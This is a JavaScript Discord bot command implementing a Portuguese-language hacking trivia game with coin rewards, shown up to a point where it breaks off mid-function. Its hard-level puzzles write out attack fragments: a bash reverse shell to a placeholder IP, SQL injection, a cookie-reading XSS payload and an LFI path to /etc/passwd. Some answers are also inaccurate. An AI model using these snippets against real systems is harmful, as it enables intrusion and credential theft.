// Comando hack - KaliHack Game (metodologia KISS)
module.exports = {
  name: 'hack',
  description: 'Entrar no mundo do hacking - resolva puzzles e ganhe coins',
  category: 'games',
  adminOnly: false,
  
  async execute(message, args) {
    try {
      const { PrismaClient } = require('@prisma/client');
      const prisma = new PrismaClient();
      
      const subcommand = args[0]?.toLowerCase();
      
      switch (subcommand) {
        case 'puzzle':
          const difficulty = args[1]?.toLowerCase() || 'easy';
          return await this.startPuzzle(message, prisma, difficulty);
        case 'contract':
          return await this.showContracts(message, prisma);
        case 'accept':
          const contractNumber = parseInt(args[1]);
          return await this.acceptContract(message, contractNumber, prisma);
        case 'active':
          return await this.showActiveContract(message, prisma);
        case 'stats':
          return await this.showStats(message, prisma);
        case 'leaderboard':
        case 'ranking':
          return await this.showLeaderboard(message, prisma);
        case 'help':
          return await this.showHelp(message);
        default:
          return await this.showMain(message, prisma);
      }
      
      await prisma.$disconnect();
      
    } catch (error) {
      console.log('Erro no hack:', error.message);
      return message.reply('❌ Erro no sistema de hacking. Tente novamente.');
    }
  },
  
  async showMain(message, prisma) {
    // Buscar stats do usuário
    const userStats = await this.getUserStats(message.author.id, message.guild.id, prisma);
    
    return message.reply({
      embeds: [{
        title: '🔒 KaliHack - Sistema de Hacking',
        description: '**Bem-vindo ao mundo underground do hacking!**\n\nResolva puzzles de código, complete contratos e ganhe coins.',
        fields: [
          { name: '🧩 Puzzles', value: 'l~hack puzzle [easy/medium/hard]', inline: true },
          { name: '📋 Contratos', value: 'l~hack contract', inline: true },
          { name: '🏆 Ranking', value: 'l~hack leaderboard', inline: true },
          { name: '📊 Stats', value: `${userStats.puzzlesSolved} puzzles resolvidos`, inline: true },
          { name: '💰 Ganhos Totais', value: `${userStats.totalEarnings} coins`, inline: true },
          { name: '🎯 Nível', value: this.getHackerLevel(userStats.puzzlesSolved), inline: true }
        ],
        color: 0x00ff00,
        footer: { text: 'Use l~hack help para ver todos os comandos' }
      }]
    });
  },
  
  async startPuzzle(message, prisma, difficulty = 'easy') {
    // Verificar cooldown
    const lastPuzzle = await prisma.hackGame.findFirst({
      where: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'puzzle'
      },
      orderBy: { createdAt: 'desc' }
    });
    
    if (lastPuzzle) {
      const timeSince = Date.now() - lastPuzzle.createdAt.getTime();
      if (timeSince < 60000) { // 1 minuto de cooldown
        return message.reply('⏰ Aguarde 1 minuto antes de resolver outro puzzle!');
      }
    }
    
    const puzzle = this.generatePuzzle(difficulty);
    
    const embed = {
      title: `🧩 Puzzle de Hacking - ${puzzle.difficulty}`,
      description: `**${puzzle.question}**`,
      fields: [
        { name: '💰 Recompensa', value: `${puzzle.reward} coins`, inline: true },
        { name: '⏱️ Tempo', value: '2 minutos', inline: true },
        { name: '🎯 Dificuldade', value: puzzle.difficulty, inline: true }
      ],
      color: puzzle.difficulty === 'easy' ? 0x00ff00 : puzzle.difficulty === 'medium' ? 0xffa500 : 0xff0000,
      footer: { text: 'Digite sua resposta em uma linha de código!' }
    };
    
    await message.reply({ embeds: [embed] });
    
    // Aguardar resposta
    const filter = (m) => m.author.id === message.author.id;
    
    try {
      const collected = await message.channel.awaitMessages({
        filter,
        max: 1,
        time: 120000,
        errors: ['time']
      });
      
      const answer = collected.first().content.trim();
      
      if (answer.toLowerCase() === puzzle.solution.toLowerCase()) {
        // Salvar sucesso
        await this.savePuzzleResult(message.author.id, message.guild.id, puzzle, true, prisma);
        
        // Converter dinheiro do jogo para coins (1:1 conversão)
        const totalCoins = await this.addCoinsToUser(message.author.id, message.guild.id, puzzle.reward, prisma);
        
        // Verificar conquistas relacionadas a hack
        let achievementNotification = '';
        try {
          const achievementsModule = require('./achievements');
          const userData = await achievementsModule.getUserCompleteData(message.author.id, message.guild.id, prisma);
          const unlockedAchievements = await achievementsModule.checkAchievements(userData);
          
          // Verificar conquistas de hack
          const hackAchievements = unlockedAchievements.filter(a => 
            ['novice_hacker', 'elite_hacker', 'game_god'].includes(a.id)
          );
          
          if (hackAchievements.length > 0) {
            achievementNotification = `\n\n🏆 **Conquista desbloqueada!** ${hackAchievements[0].emoji} ${hackAchievements[0].name}`;
            await achievementsModule.giveRewards(message.author.id, message.guild.id, hackAchievements, prisma);
          }
        } catch (error) {
          console.log('Erro verificando conquistas de hack:', error.message);
        }
        
        // Verificar se há contrato ativo e atualizar progresso
        const contractMessage = await this.checkContractProgress(message.author.id, message.guild.id, prisma);
        
        const successEmbed = {
          title: '✅ Puzzle Resolvido!',
          description: `**Parabéns!** Você ganhou **${puzzle.reward} coins**!${achievementNotification}`,
          fields: [
            { name: '💡 Resposta', value: puzzle.solution, inline: true },
            { name: '🪙 Coins Ganhos', value: `${puzzle.reward} coins`, inline: true },
            { name: '💰 Total de Coins', value: `${totalCoins} coins`, inline: true }
          ],
          color: 0x00ff00,
          footer: { text: 'Continue resolvendo puzzles para ganhar mais coins! • Use l~achievements para ver suas conquistas' }
        };
        
        // Adicionar informação do contrato se houver
        if (contractMessage) {
          successEmbed.fields.push({ name: '📋 Contrato', value: contractMessage, inline: false });
        }
        
        return message.reply({ embeds: [successEmbed] });
      } else {
        // Salvar falha
        await this.savePuzzleResult(message.author.id, message.guild.id, puzzle, false, prisma);
        
        return message.reply({
          embeds: [{
            title: '❌ Resposta Incorreta',
            description: 'Não foi dessa vez!',
            fields: [
              { name: '💡 Resposta correta', value: puzzle.solution, inline: true },
              { name: '🎯 Sua resposta', value: answer, inline: true }
            ],
            color: 0xff0000,
            footer: { text: 'Tente novamente em 1 minuto!' }
          }]
        });
      }
      
    } catch (error) {
      return message.reply({
        embeds: [{
          title: '⏰ Tempo Esgotado!',
          description: `O puzzle expirou. A resposta era: **${puzzle.solution}**`,
          color: 0xffa500,
          footer: { text: 'Tente ser mais rápido da próxima vez!' }
        }]
      });
    }
  },
  
  generatePuzzle(difficulty = 'easy') {
    const puzzles = {
      easy: [
        {
          question: 'Complete o código:\n```python\nprint("Hello, ____!")\n```',
          solution: 'print("Hello, World!")',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual comando lista arquivos no Linux?',
          solution: 'ls',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Complete: let x = ____; // para criar uma variável em JavaScript com o valor 0',
          solution: 'let x = 0;',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual comando mostra o diretório atual no Linux?',
          solution: 'pwd',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Complete:\n```html\n<h1>____</h1>\n```\nPara criar um título "Olá Mundo"',
          solution: '<h1>Olá Mundo</h1>',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual extensão de arquivo Python?',
          solution: '.py',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Complete:\n```css\nbody {\n  color: ____;\n}\n```\nPara texto vermelho',
          solution: 'red',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual comando Linux para criar diretório?',
          solution: 'mkdir',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Complete:\n```javascript\nconsole.____("Hello");\n```',
          solution: 'log',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual porta padrão do HTTP?',
          solution: '80',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Complete:\n```python\nif x == 5:\n    print("____")\n```\nPara imprimir "correto"',
          solution: 'correto',
          reward: 10,
          difficulty: 'Fácil'
        },
        {
          question: 'Qual comando Linux para ver conteúdo de arquivo?',
          solution: 'cat',
          reward: 10,
          difficulty: 'Fácil'
        }
      ],
      medium: [
        {
          question: 'Complete o loop:\n```javascript\nfor(let i = 0; i < 10; ____) {\n  console.log(i);\n}\n```',
          solution: 'for(let i = 0; i < 10; i++)',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual comando mostra processos ativos no Linux?',
          solution: 'ps',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete a função:\n```python\ndef fibonacci(n):\n    if n <= 1:\n        return ____\n```',
          solution: 'return n',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete o comando Git:\n```bash\ngit ____ origin main\n```\nPara enviar commits',
          solution: 'push',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual porta padrão do HTTPS?',
          solution: '443',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete:\n```sql\nSELECT * FROM users WHERE age ____ 18;\n```\nPara maiores de idade',
          solution: '>',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete:\n```python\nwith open("file.txt", "____") as f:\n    content = f.read()\n```',
          solution: 'r',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual comando Linux para alterar permissões?',
          solution: 'chmod',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete:\n```javascript\nconst arr = [1,2,3];\nconst doubled = arr.____((x) => x * 2);\n```',
          solution: 'map',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual comando para matar processo por PID?',
          solution: 'kill',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete:\n```python\ntry:\n    # código\nexcept ____:\n    print("Erro")\n```\nPara capturar qualquer exceção',
          solution: 'Exception',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual status HTTP para "Não encontrado"?',
          solution: '404',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Complete:\n```bash\ngrep "____" arquivo.txt\n```\nPara buscar padrão',
          solution: 'pattern',
          reward: 25,
          difficulty: 'Médio'
        },
        {
          question: 'Qual comando Docker para listar containers?',
          solution: 'docker ps',
          reward: 25,
          difficulty: 'Médio'
        }
      ],
      hard: [
        {
          question: 'Complete o SQL injection:\n```sql\nSELECT * FROM users WHERE id = \'{user_input}\' ____ \'1\'=\'1\'\n```',
          solution: 'OR',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual comando netcat escuta na porta 4444?',
          solution: 'nc -l 4444',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete o buffer overflow:\n```c\nchar buffer[____];\nstrcpy(buffer, user_input);\n```\nQual tamanho é vulnerável?',
          solution: '64',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete o payload XSS:\n```html\n<script>alert(____)</script>\n```\nPara exibir cookies',
          solution: 'document.cookie',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual ferramenta para scan de portas?',
          solution: 'nmap',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete:\n```bash\nsudo ____ -u www-data /bin/bash\n```\nPara executar como outro usuário',
          solution: 'su',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual hash mais comum para senhas?',
          solution: 'md5',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete o reverse shell:\n```bash\nbash -i >& /dev/tcp/IP/____ 0>&1\n```\nQual parâmetro falta?',
          solution: 'PORT',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual ferramenta para interceptar tráfego HTTP?',
          solution: 'wireshark',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete:\n```python\nimport ____\nos.system("whoami")\n```\nPara executar comandos do sistema',
          solution: 'os',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual arquivo contém senhas no Linux?',
          solution: '/etc/shadow',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete o SQL Union:\n```sql\nSELECT name FROM users ____ SELECT password FROM admin\n```',
          solution: 'UNION',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual comando para escalação de privilégios?',
          solution: 'sudo',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete:\n```bash\nfind / -______ 2>/dev/null\n```\nPara arquivos com SUID',
          solution: 'perm +4000',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Qual porta padrão do SSH?',
          solution: '22',
          reward: 50,
          difficulty: 'Difícil'
        },
        {
          question: 'Complete o LFI:\n```\nhttp://site.com/page.php?file=____\n```\nPara ler /etc/passwd',
          solution: '../../../etc/passwd',
          reward: 50,
          difficulty: 'Difícil'
        }
      ]
    };
    
    const categoryPuzzles = puzzles[difficulty] || puzzles.easy;
    return categoryPuzzles[Math.floor(Math.random() * categoryPuzzles.length)];
  },
  
  async showContracts(message, prisma) {
    const contracts = this.generateContracts();
    
    const contractList = contracts.map((contract, index) => {
      return `**${index + 1}.** ${contract.title}\n💰 **${contract.payment} coins** | 🎯 ${contract.difficulty} | ⏱️ ${contract.deadline}`;
    }).join('\n\n');
    
    return message.reply({
      embeds: [{
        title: '📋 Contratos de Hacking Disponíveis',
        description: contractList,
        fields: [
          { name: '📝 Como aceitar', value: 'Use `l~hack accept [número]`', inline: true },
          { name: '⚠️ Aviso', value: 'Só é possível ter 1 contrato ativo', inline: true }
        ],
        color: 0x9932cc,
        footer: { text: 'Contratos resetam a cada hora' }
      }]
    });
  },
  
  async showActiveContract(message, prisma) {
    // Buscar contrato ativo do usuário
    const activeContract = await prisma.hackGame.findFirst({
      where: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'contract',
        completed: false
      },
      orderBy: { createdAt: 'desc' }
    });
    
    if (!activeContract) {
      return message.reply({
        embeds: [{
          title: '📋 Nenhum Contrato Ativo',
          description: 'Você não possui contratos ativos no momento.',
          fields: [
            { name: '💡 Dica', value: 'Use `l~hack contract` para ver contratos disponíveis', inline: true },
            { name: '✅ Aceitar', value: 'Use `l~hack accept [número]` para aceitar um contrato', inline: true }
          ],
          color: 0x808080,
          footer: { text: 'Aceite um contrato para começar sua missão!' }
        }]
      });
    }
    
    const contractData = JSON.parse(activeContract.data);
    const startTime = activeContract.createdAt.getTime();
    const currentTime = Date.now();
    const elapsedTime = currentTime - startTime;
    
    // Converter deadline em milliseconds (assumindo formato "24h", "48h", etc.)
    const deadlineHours = parseInt(contractData.deadline.replace('h', ''));
    const totalTime = deadlineHours * 60 * 60 * 1000; // em milliseconds
    
    // Calcular progresso de tempo
    const timeProgress = Math.min((elapsedTime / totalTime) * 100, 100);
    const timeRemaining = Math.max(totalTime - elapsedTime, 0);
    
    // Barra de progresso visual para tempo
    const barLength = 20;
    const filledBars = Math.floor((timeProgress / 100) * barLength);
    const timeProgressBar = '🟩'.repeat(filledBars) + '⬜'.repeat(barLength - filledBars);
    
    // Formatar tempo restante
    const hoursLeft = Math.floor(timeRemaining / (1000 * 60 * 60));
    const minutesLeft = Math.floor((timeRemaining % (1000 * 60 * 60)) / (1000 * 60));
    
    // Buscar puzzles resolvidos relacionados ao contrato (simulado por enquanto)
    const puzzlesSolvedForContract = await prisma.hackGame.count({
      where: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'puzzle',
        completed: true,
        success: true,
        createdAt: { gte: activeContract.createdAt }
      }
    });
    
    // Progresso dos puzzles
    const puzzleProgress = Math.min((puzzlesSolvedForContract / contractData.puzzlesRequired) * 100, 100);
    const puzzleFilledBars = Math.floor((puzzleProgress / 100) * barLength);
    const puzzleProgressBar = '🔵'.repeat(puzzleFilledBars) + '⬜'.repeat(barLength - puzzleFilledBars);
    
    // Status do contrato
    let status = '🔄 Em Progresso';
    let statusColor = 0xffa500;
    
    if (timeRemaining === 0) {
      status = '⏰ Expirado';
      statusColor = 0xff0000;
    } else if (puzzlesSolvedForContract >= contractData.puzzlesRequired) {
      status = '✅ Pronto para Finalizar';
      statusColor = 0x00ff00;
    }
    
    // Log de atividades
    const recentPuzzles = await prisma.hackGame.findMany({
      where: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'puzzle',
        completed: true,
        createdAt: { gte: activeContract.createdAt }
      },
      orderBy: { createdAt: 'desc' },
      take: 3
    });
    
    const activityLog = recentPuzzles.map((puzzle, index) => {
      const puzzleData = JSON.parse(puzzle.data);
      const timeAgo = Math.floor((Date.now() - puzzle.createdAt.getTime()) / (1000 * 60));
      const status = puzzle.success ? '✅' : '❌';
      return `${status} ${puzzleData.difficulty} - ${timeAgo}min atrás`;
    }).join('\n') || 'Nenhuma atividade ainda';
    
    return message.reply({
      embeds: [{
        title: `📋 Contrato Ativo: ${contractData.title}`,
        description: `**${contractData.description}**\n\n**Status:** ${status}`,
        fields: [
          {
            name: '⏱️ Progresso de Tempo',
            value: `${timeProgressBar}\n${hoursLeft}h ${minutesLeft}m restantes (${timeProgress.toFixed(1)}%)`,
            inline: false
          },
          {
            name: '🧩 Progresso dos Puzzles',
            value: `${puzzleProgressBar}\n${puzzlesSolvedForContract}/${contractData.puzzlesRequired} puzzles completos (${puzzleProgress.toFixed(1)}%)`,
            inline: false
          },
          {
            name: '💰 Pagamento', 
            value: `${contractData.payment} coins`, 
            inline: true
          },
          {
            name: '🎯 Dificuldade', 
            value: contractData.difficulty, 
            inline: true
          },
          {
            name: '📊 Log de Atividades',
            value: activityLog,
            inline: false
          }
        ],
        color: statusColor,
        footer: { 
          text: puzzlesSolvedForContract >= contractData.puzzlesRequired ? 
            'Contrato completo! Continue resolvendo puzzles para ganhar coins.' : 
            'Continue resolvendo puzzles para completar o contrato!' 
        },
        timestamp: new Date()
      }]
    });
  },
  
  generateContracts() {
    const allContracts = [
      {
        title: '🏦 Invasão Bancária',
        description: 'Invada o sistema de um banco fictício. Resolva 3 puzzles consecutivos.',
        payment: 200,
        difficulty: 'Difícil',
        deadline: '48h',
        puzzlesRequired: 3
      },
      {
        title: '🕸️ Hack de Rede Social',
        description: 'Encontre vulnerabilidades em uma rede social. Complete 2 puzzles médios.',
        payment: 100,
        difficulty: 'Médio',
        deadline: '24h',
        puzzlesRequired: 2
      },
      {
        title: '🔓 Desbloqueio de Sistema',
        description: 'Desbloqueie um sistema básico. Resolva 1 puzzle fácil.',
        payment: 50,
        difficulty: 'Fácil',
        deadline: '12h',
        puzzlesRequired: 1
      },
      {
        title: '🎮 Hack de Gaming Platform',
        description: 'Infiltre-se na plataforma de jogos mais popular. Bypass de autenticação necessário.',
        payment: 150,
        difficulty: 'Médio',
        deadline: '36h',
        puzzlesRequired: 2
      },
      {
        title: '🏢 Espionagem Corporativa',
        description: 'Obtenha dados confidenciais de uma multinacional. Máximo sigilo exigido.',
        payment: 300,
        difficulty: 'Difícil',
        deadline: '72h',
        puzzlesRequired: 4
      },
      {
        title: '🚗 Sistema de Traffic Control',
        description: 'Acesse o sistema de controle de tráfego da cidade. Missão de baixo risco.',
        payment: 75,
        difficulty: 'Fácil',
        deadline: '18h',
        puzzlesRequired: 1
      },
      {
        title: '🎯 Penetration Testing',
        description: 'Teste a segurança de um servidor web. Encontre todas as vulnerabilidades.',
        payment: 120,
        difficulty: 'Médio',
        deadline: '30h',
        puzzlesRequired: 2
      },
      {
        title: '🔒 Quebra de Criptografia',
        description: 'Decifre mensagens criptografadas de uma organização secreta.',
        payment: 250,
        difficulty: 'Difícil',
        deadline: '60h',
        puzzlesRequired: 3
      },
      {
        title: '📱 Mobile App Exploit',
        description: 'Encontre falhas de segurança em um aplicativo móvel popular.',
        payment: 90,
        difficulty: 'Fácil',
        deadline: '20h',
        puzzlesRequired: 1
      },
      {
        title: '🌐 DNS Poisoning Attack',
        description: 'Redirecione tráfego de DNS para servidores controlados. Operação complexa.',
        payment: 180,
        difficulty: 'Médio',
        deadline: '42h',
        puzzlesRequired: 3
      },
      {
        title: '🏛️ Government Database',
        description: 'MISSÃO EXTREMA: Acesse banco de dados governamental. Alto risco!',
        payment: 500,
        difficulty: 'Difícil',
        deadline: '96h',
        puzzlesRequired: 5
      },
      {
        title: '💳 Credit Card Fraud Analysis',
        description: 'Analise padrões de fraude em transações financeiras. Trabalho de consultoria.',
        payment: 130,
        difficulty: 'Médio',
        deadline: '28h',
        puzzlesRequired: 2
      },
      {
        title: '🔌 IoT Device Hacking',
        description: 'Comprometa uma rede de dispositivos IoT domésticos.',
        payment: 110,
        difficulty: 'Médio',
        deadline: '24h',
        puzzlesRequired: 2
      },
      {
        title: '🎬 Streaming Platform Breach',
        description: 'Acesse contas premium de uma plataforma de streaming.',
        payment: 85,
        difficulty: 'Fácil',
        deadline: '16h',
        puzzlesRequired: 1
      },
      {
        title: '🏥 Hospital System Audit',
        description: 'Auditoria de segurança em sistema hospitalar. Dados sensíveis envolvidos.',
        payment: 220,
        difficulty: 'Difícil',
        deadline: '54h',
        puzzlesRequired: 3
      },
      {
        title: '📧 Email Server Compromise',
        description: 'Intercepte comunicações de email de uma empresa rival.',
        payment: 160,
        difficulty: 'Médio',
        deadline: '32h',
        puzzlesRequired: 2
      },
      {
        title: '🎓 University Network Hack',
        description: 'Acesse o sistema acadêmico para modificar notas. Operação estudantil.',
        payment: 70,
        difficulty: 'Fácil',
        deadline: '14h',
        puzzlesRequired: 1
      },
      {
        title: '🛡️ Firewall Bypass Challenge',
        description: 'Contorne o sistema de firewall mais avançado do mercado.',
        payment: 280,
        difficulty: 'Difícil',
        deadline: '66h',
        puzzlesRequired: 4
      },
      {
        title: '🚀 Space Agency Infiltration',
        description: 'ULTRA SECRETO: Obtenha dados de missões espaciais confidenciais.',
        payment: 450,
        difficulty: 'Difícil',
        deadline: '84h',
        puzzlesRequired: 5
      },
      {
        title: '💻 Software Piracy Operation',
        description: 'Crie sistema de distribuição de software crackeado.',
        payment: 95,
        difficulty: 'Fácil',
        deadline: '22h',
        puzzlesRequired: 1
      }
    ];
    
    // Selecionar 5 contratos aleatórios para exibir
    const shuffled = allContracts.sort(() => 0.5 - Math.random());
    return shuffled.slice(0, 5);
  },
  
  async acceptContract(message, contractNumber, prisma) {
    const contracts = this.generateContracts();
    
    if (!contractNumber || contractNumber < 1 || contractNumber > contracts.length) {
      return message.reply(`❌ Número de contrato inválido! Use um número de 1 a ${contracts.length}.`);
    }
    
    // Verificar se já tem contrato ativo
    const activeContract = await prisma.hackGame.findFirst({
      where: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'contract',
        completed: false
      }
    });
    
    if (activeContract) {
      return message.reply('❌ Você já tem um contrato ativo! Complete-o primeiro.');
    }
    
    const contract = contracts[contractNumber - 1];
    
    // Salvar contrato no banco como ATIVO (não completado)
    await prisma.hackGame.create({
      data: {
        userId: message.author.id,
        guildId: message.guild.id,
        type: 'contract',
        data: JSON.stringify(contract),
        completed: false,
        success: false
      }
    });
    
    return message.reply({
      embeds: [{
        title: '✅ Contrato Aceito!',
        description: `**${contract.title}**\n\n${contract.description}`,
        fields: [
          { name: '💰 Pagamento', value: `${contract.payment} coins`, inline: true },
          { name: '⏱️ Prazo', value: contract.deadline, inline: true },
          { name: '🎯 Dificuldade', value: contract.difficulty, inline: true },
          { name: '🧩 Puzzles Necessários', value: `${contract.puzzlesRequired} puzzles`, inline: true },
          { name: '📱 Progresso', value: 'Use `l~hack active` para acompanhar', inline: true }
        ],
        color: 0x00ff00,
        footer: { text: 'Complete puzzles para avançar no contrato!' }
      }]
    });
  },
  
  async showStats(message, prisma) {
    const userStats = await this.getUserStats(message.author.id, message.guild.id, prisma);
    const userRank = await this.getUserRank(message.author.id, message.guild.id, prisma);
    
    return message.reply({
      embeds: [{
        title: '📊 Suas Estatísticas de Hacker',
        fields: [
          { name: '🧩 Puzzles Resolvidos', value: userStats.puzzlesSolved.toString(), inline: true },
          { name: '💰 Coins Ganhos', value: `${userStats.totalEarnings} coins`, inline: true },
          { name: '🏆 Ranking', value: `#${userRank}`, inline: true },
          { name: '📈 Taxa de Sucesso', value: `${userStats.successRate}%`, inline: true },
          { name: '📋 Contratos Completados', value: userStats.contractsCompleted.toString(), inline: true },
          { name: '🎯 Nível', value: this.getHackerLevel(userStats.puzzlesSolved), inline: true }
        ],
        color: 0x9932cc,
        footer: { text: 'Continue hackeando para melhorar suas stats!' }
      }]
    });
  },
  
  async showLeaderboard(message, prisma) {
    const topHackers = await this.getTopHackers(message.guild.id, prisma);
    
    const leaderboardText = topHackers.map((hacker, index) => {
      const medal = index === 0 ? '🥇' : index === 1 ? '🥈' : index === 2 ? '🥉' : `${index + 1}.`;
      return `${medal} <@${hacker.userId}> - ${hacker.puzzlesSolved} puzzles (${hacker.totalEarnings} coins)`;
    }).join('\n');
    
    return message.reply({
      embeds: [{
        title: '🏆 Leaderboard de Hackers',
        description: leaderboardText || 'Nenhum hacker encontrado ainda!',
        color: 0xffd700,
        footer: { text: 'Top 10 hackers do servidor' }
      }]
    });
  },
  
  async showHelp(message) {
    return message.reply({
      embeds: [{
        title: '🔒 KaliHack - Comandos',
        description: 'Sistema completo de hacking para ganhar coins!',
        fields: [
          { name: '🧩 Puzzles', value: '`l~hack puzzle [easy/medium/hard]`\nResolva puzzles de código', inline: false },
          { name: '📋 Contratos', value: '`l~hack contract`\nVer contratos disponíveis', inline: false },
          { name: '✅ Aceitar', value: '`l~hack accept [número]`\nAceitar um contrato', inline: false },
          { name: '� Contrato Ativo', value: '`l~hack active`\nVer progresso do contrato atual', inline: false },
          { name: '�📊 Stats', value: '`l~hack stats`\nVer suas estatísticas', inline: false },
          { name: '🏆 Ranking', value: '`l~hack leaderboard`\nVer ranking do servidor', inline: false }
        ],
        color: 0x00ff00,
        footer: { text: 'Ganhe coins resolvendo puzzles!' }
      }]
    });
  },
  
  async getUserStats(userId, guildId, prisma) {
    const puzzles = await prisma.hackGame.findMany({
      where: {
        userId,
        guildId,
        type: 'puzzle',
        completed: true
      }
    });
    
    const contracts = await prisma.hackGame.findMany({
      where: {
        userId,
        guildId,
        type: 'contract',
        completed: true
      }
    });
    
    const puzzlesSolved = puzzles.filter(p => p.success).length;
    const totalAttempts = puzzles.length;
    const successRate = totalAttempts > 0 ? Math.round((puzzlesSolved / totalAttempts) * 100) : 0;
    
    // Calcular ganhos totais
    let totalEarnings = 0;
    puzzles.forEach(puzzle => {
      if (puzzle.success) {
        const data = JSON.parse(puzzle.data);
        totalEarnings += data.reward || 0;
      }
    });
    
    contracts.forEach(contract => {
      const data = JSON.parse(contract.data);
      totalEarnings += data.payment || 0;
    });
    
    return {
      puzzlesSolved,
      totalAttempts,
      successRate,
      contractsCompleted: contracts.length,
      totalEarnings
    };
  },
  
  async getUserRank(userId, guildId, prisma) {
    const allUsers = await this.getTopHackers(guildId, prisma);
    const userIndex = allUsers.findIndex(user => user.userId === userId);
    return userIndex !== -1 ? userIndex + 1 : 'N/A';
  },
  
  async getTopHackers(guildId, prisma) {
    const hackGames = await prisma.hackGame.findMany({
      where: {
        guildId,
        type: 'puzzle',
        completed: true,
        success: true
      }
    });
    
    // Agrupar por usuário
    const userStats = {};
    hackGames.forEach(game => {
      if (!userStats[game.userId]) {
        userStats[game.userId] = { puzzlesSolved: 0, totalEarnings: 0 };
      }
      userStats[game.userId].puzzlesSolved++;
      
      const data = JSON.parse(game.data);
      userStats[game.userId].totalEarnings += data.reward || 0;
    });
    
    // Converter para array e ordenar
    return Object.entries(userStats)
      .map(([userId, stats]) => ({ userId, ...stats }))
      .sort((a, b) => b.puzzlesSolved - a.puzzlesSolved)
      .slice(0, 10);
  },
  
  getHackerLevel(puzzlesSolved) {
    if (puzzlesSolved >= 100) return '👑 Elite Hacker';
    if (puzzlesSolved >= 75) return '🔥 Master Hacker';
    if (puzzlesSolved >= 50) return '⚡ Expert Hacker';
    if (puzzlesSolved >= 30) return '🎯 Advanced Hacker';
    if (puzzlesSolved >= 20) return '💻 Intermediate Hacker';
    if (puzzlesSolved >= 10) return '🚀 Junior Hacker';
    if (puzzlesSolved >= 5) return '🌟 Novice Hacker';
    return '👶 Script Kiddie';
  },
  
  async savePuzzleResult(userId, guildId, puzzle, success, prisma) {
    try {
      await prisma.hackGame.create({
        data: {
          userId,
          guildId,
          type: 'puzzle',
          data: JSON.stringify(puzzle),
          success,
          completed: true
        }
      });
    } catch (error) {
      console.error('Erro ao salvar resultado:', error);
    }
  },
  
  async addCoinsToUser(userId, guildId, amount, prisma) {
    try {
      // Buscar economia do usuário
      let economy = await prisma.economy.findUnique({
        where: {
          userId_guildId: {
            userId: userId,
            guildId: guildId
          }
        }
      });
      
      // Se não existe, criar
      if (!economy) {
        economy = await prisma.economy.create({
          data: {
            userId: userId,
            guildId: guildId,
            coins: amount
          }
        });
      } else {
        // Atualizar coins existentes
        economy = await prisma.economy.update({
          where: {
            userId_guildId: {
              userId: userId,
              guildId: guildId
            }
          },
          data: {
            coins: { increment: amount }
          }
        });
      }
      
      return economy.coins;
    } catch (error) {
      console.error('Erro ao adicionar coins:', error);
      return null;
    }
  },
  
  async checkContractProgress(userId, guildId, prisma) {
    try {
      // Buscar contrato ativo
      const activeContract = await prisma.hackGame.findFirst({
        where: {
          userId: userId,
          guildId: guildId,
          type: 'contract',
          completed: false
        },
        orderBy: { createdAt: 'desc' }
      });
      
      if (!activeContract) {
        return null; // Sem contrato ativo
      }
      
      const contractData = JSON.parse(activeContract.data);
      
      // Verificar se o contrato expirou
      const startTime = activeContract.createdAt.getTime();
      const currentTime = Date.now();
      const deadlineHours = parseInt(contractData.deadline.replace('h', ''));
      const totalTime = deadlineHours * 60 * 60 * 1000;
      
      if (currentTime - startTime >= totalTime) {
        // Contrato expirado - marcar como falhou
        await prisma.hackGame.update({
          where: { id: activeContract.id },
          data: { 
            completed: true,
            success: false
          }
        });
        
        return '⏰ **Contrato Expirado!** Tempo limite ultrapassado.';
      }
      
      // Contar puzzles resolvidos desde o início do contrato
      const puzzlesSolved = await prisma.hackGame.count({
        where: {
          userId: userId,
          guildId: guildId,
          type: 'puzzle',
          completed: true,
          success: true,
          createdAt: { gte: activeContract.createdAt }
        }
      });
      
      // Verificar se o contrato foi completado
      if (puzzlesSolved >= contractData.puzzlesRequired) {
        // Completar contrato e dar recompensa
